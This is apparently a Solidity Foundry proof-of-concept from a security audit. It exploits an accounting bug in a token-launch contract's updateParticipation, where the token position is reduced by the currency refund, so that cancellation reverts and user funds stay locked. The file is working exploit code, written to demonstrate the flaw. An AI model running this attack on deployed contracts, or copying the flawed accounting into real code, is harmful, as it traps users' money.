// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L11_r1 is ExhibitHarness {
    bytes32 constant NEW_PART_ID = "attackerNewParticipation_01";
    bytes32 constant USER2_PART_ID = "user2Participation000001";
    bytes32 constant USER2_ID = "user2UserId00000000001";

    function _setPriceTwo() internal {
        vm.startPrank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true})
        );
        vm.stopPrank();
    }

    function _doParticipate(address user, bytes32 partId, bytes32 userId, uint256 tokenAmount) internal {
        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(request));
        vm.startPrank(user);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount));
        launch.participate(request, sig);
        vm.stopPrank();
    }

    function _cancelCalldata(bytes32 partId, bytes32 userId, address user) internal view returns (bytes memory) {
        CancelParticipationRequest memory request = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        return abi.encodeWithSelector(
            Launch.cancelParticipation.selector, request, _signRequest(abi.encode(request))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();
        _setPriceTwo(); // price != 1 exposes the token/currency unit mix-up

        // Normal users participate (price 2 => 1000 tokens cost 2000 currency)
        _doParticipate(user1, testLaunchParticipationId, testUserId, 1000 * 10 ** launch.tokenDecimals());
        _doParticipate(user2, USER2_PART_ID, USER2_ID, 500 * 10 ** launch.tokenDecimals());

        _victim(user1);
        _measureToken(address(currency));

        // Probe before: a fresh legitimate cancel by another user succeeds
        vm.prank(user2);
        (bool okBefore,) = address(launch).call(_cancelCalldata(USER2_PART_ID, USER2_ID, user2));
        _probe("cancel_participation", address(launch), _cancelCalldata(USER2_PART_ID, USER2_ID, user2));
        assertTrue(okBefore, "probe before failed");

        // ---- Attack: user1 updates participation to a smaller token amount ----
        _attacker(user1);
        UpdateParticipationRequest memory upd = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_PART_ID,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 500 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        vm.startPrank(user1);
        launch.updateParticipation(upd, _signRequest(abi.encode(upd)));
        vm.stopPrank();

        // Accounting bug: user's token position was reduced by the CURRENCY refund
        // (1000e18) instead of the token delta (500e18), leaving 0 instead of 500e18.
        assertEq(
            launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId),
            0,
            "expected corrupted (zero) token accounting"
        );

        // Probe after: a fresh legitimate cancel of the new participation now
        // underflows (0 - 500e18) and reverts, permanently locking user1's funds.
        bytes memory afterData = _cancelCalldata(NEW_PART_ID, testUserId, user1);
        vm.prank(user1);
        (bool okAfter,) = address(launch).call(afterData);
        _probe("cancel_participation", address(launch), afterData);
        assertFalse(okAfter, "cancel should be blocked by corrupted accounting");

        // user1 paid 2000, got 1000 refunded, and 1000 currency is stuck in the contract
        assertEq(currency.balanceOf(user1), 1000 * 10 ** currency.decimals(), "user1 balance");
        assertEq(
            currency.balanceOf(address(launch)), 1000 * 10 ** currency.decimals(), "locked funds in Launch"
        );
    }
}
